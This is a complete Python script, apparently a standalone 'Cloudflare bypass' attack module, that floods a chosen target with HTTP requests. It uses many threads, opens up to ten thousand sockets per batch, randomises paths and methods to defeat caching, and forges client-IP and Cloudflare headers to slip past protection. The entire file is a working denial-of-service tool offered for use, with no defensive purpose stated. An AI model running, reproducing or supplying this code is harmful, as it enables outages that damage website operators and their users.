#!/usr/bin/env python3
"""
CLF (Cloudflare) Bypass Attack Module - Advanced Cloudflare Bypasses
"""
import socket
import threading
import time
import random
import argparse
import string
import sys

class CLFBypassAttack:
    def __init__(self, target, port, threads, duration):
        self.target = target
        self.port = int(port)
        self.threads = int(threads)
        self.duration = self.parse_duration(duration)
        self.running = True
        self.requests_sent = 0
        
        # Real and updated User Agents for maximum Cloudflare bypass
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Android 13; Mobile; rv:109.0) Gecko/109.0 Firefox/120.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36'
        ]
        
        self.paths = ['/', '/index.html', '/home', '/api', '/v1', '/v2', '/admin', '/login', '/search', '/products', '/cdn-cgi', '/cdn-cgi/challenge-platform']
        self._requests = [self.generate_request().encode() for _ in range(100)]

    def parse_duration(self, duration_str):
        """Parses duration in seconds"""
        if duration_str.endswith('s'):
            return int(duration_str[:-1])
        elif duration_str.endswith('m'):
            return int(duration_str[:-1]) * 60
        elif duration_str.endswith('h'):
            return int(duration_str[:-1]) * 3600
        else:
            return int(duration_str)
    
    def generate_random_ip(self):
        """Generates random IP for Cloudflare bypass"""
        return f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
    
    def generate_request(self):
        """Generates request with advanced Cloudflare bypasses"""
        user_agent = random.choice(self.user_agents)
        path = random.choice(self.paths)
        # Add random query param to bypass cache
        rand_query = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
        path = f"{path}?v={rand_query}&t={int(time.time())}"
        method = random.choice(['GET', 'POST', 'HEAD', 'OPTIONS'])
        
        # Special and advanced headers for maximum Cloudflare bypass
        headers = [
            f'{method} {path} HTTP/1.1\r\n',
            f'Host: {self.target}\r\n',
            f'User-Agent: {user_agent}\r\n',
            f'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7\r\n',
            f'Accept-Language: en-US,en;q=0.9,ro;q=0.8,fr;q=0.7,de;q=0.6\r\n',
            f'Accept-Encoding: gzip, deflate, br\r\n',
            f'Connection: keep-alive\r\n',
            f'Upgrade-Insecure-Requests: 1\r\n',
            f'Cache-Control: max-age=0\r\n',
            f'Pragma: no-cache\r\n',
            f'X-Forwarded-For: {self.generate_random_ip()}\r\n',
            f'X-Real-IP: {self.generate_random_ip()}\r\n',
            f'X-Forwarded-Proto: https\r\n',
            f'X-Originating-IP: {self.generate_random_ip()}\r\n',
            f'X-Remote-IP: {self.generate_random_ip()}\r\n',
            f'X-Remote-Addr: {self.generate_random_ip()}\r\n',
            f'X-Client-IP: {self.generate_random_ip()}\r\n',
            f'True-Client-IP: {self.generate_random_ip()}\r\n',
            f'CF-Connecting-IP: {self.generate_random_ip()}\r\n',
            f'CF-IPCountry: {random.choice(["US", "GB", "DE", "FR", "RO", "NL", "CA"])}\r\n',
            f'CF-Ray: {random.randint(1000000000, 9999999999)}-{random.choice(["CDG", "AMS", "FRA", "LHR", "EWR"])}\r\n',
            f'CF-Visitor: {{"scheme":"https"}}\r\n',
            f'Referer: {random.choice(["https://www.google.com/", "https://www.bing.com/", f"https://{self.target}/"])}\r\n',
            f'Origin: https://{self.target}\r\n',
            f'Sec-Fetch-Dest: {random.choice(["document", "empty", "image", "script"])}\r\n',
            f'Sec-Fetch-Mode: {random.choice(["navigate", "cors", "no-cors", "same-origin"])}\r\n',
            f'Sec-Fetch-Site: {random.choice(["none", "same-origin", "cross-site"])}\r\n',
            f'Sec-Ch-Ua: "Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"\r\n',
            f'Sec-Ch-Ua-Mobile: ?0\r\n',
            f'Sec-Ch-Ua-Platform: "{random.choice(["Windows", "macOS", "Linux"])}"\r\n',
            f'DNT: 1\r\n',
            f'\r\n'
        ]
        
        return ''.join(headers)

    def attack_thread(self):
        """Attack thread - extremely aggressive"""
        end_time = time.time() + self.duration
        addr = (self.target, self.port)
        reqs = self._requests
        nreq = len(reqs)

        while self.running and time.time() < end_time:
            sockets = []
            try:
                for i in range(10000): # Extreme batch size for 2M+ requests
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                        try:
                            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                        except Exception:
                            pass
                        sock.connect(addr)
                        sock.sendall(reqs[i % nreq])
                        self.requests_sent += 1
                        sockets.append(sock)
                    except Exception:
                        try:
                            sock.close()
                        except Exception:
                            pass
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
            except Exception:
                pass
            finally:
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
    
    def start(self):
        """Launches the attack"""
        print(f"[*] Launching CLF Bypass Attack on {self.target}:{self.port}")
        print(f"[*] Threads: {self.threads}")
        print(f"[*] Duration: {self.duration}s")
        print("[*] Cloudflare bypasses active...")
        print("[*] Attack in progress...")
        
        threads = []
        for i in range(self.threads):
            t = threading.Thread(target=self.attack_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        start_time = time.time()
        try:
            while self.running and time.time() < start_time + self.duration:
                time.sleep(1)
                elapsed = time.time() - start_time
                rate = self.requests_sent / elapsed if elapsed > 0 else 0
                remaining = self.duration - elapsed
                sys.stdout.write(f"\r\033[96m[*]\033[0m Attack Running | \033[93mReqs: {self.requests_sent}\033[0m | \033[92mRate: {rate:.2f} r/s\033[0m | \033[91mTime: {remaining:.0f}s\033[0m   ")
                sys.stdout.flush()
        except KeyboardInterrupt:
            pass
            
        self.running = False
        
        for t in threads:
            t.join(timeout=1)
        
        print(f"\n[*] Attack finished!")
        print(f"[*] Total requests sent: {self.requests_sent}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='CLF Bypass Attack')
    parser.add_argument('--target', required=True, help='Target IP or URL')
    parser.add_argument('--port', required=True, help='Port')
    parser.add_argument('--threads', required=True, help='Number of threads')
    parser.add_argument('--duration', required=True, help='Duration (e.g., 60s)')
    
    args = parser.parse_args()
    
    attack = CLFBypassAttack(args.target, args.port, args.threads, args.duration)
    attack.start()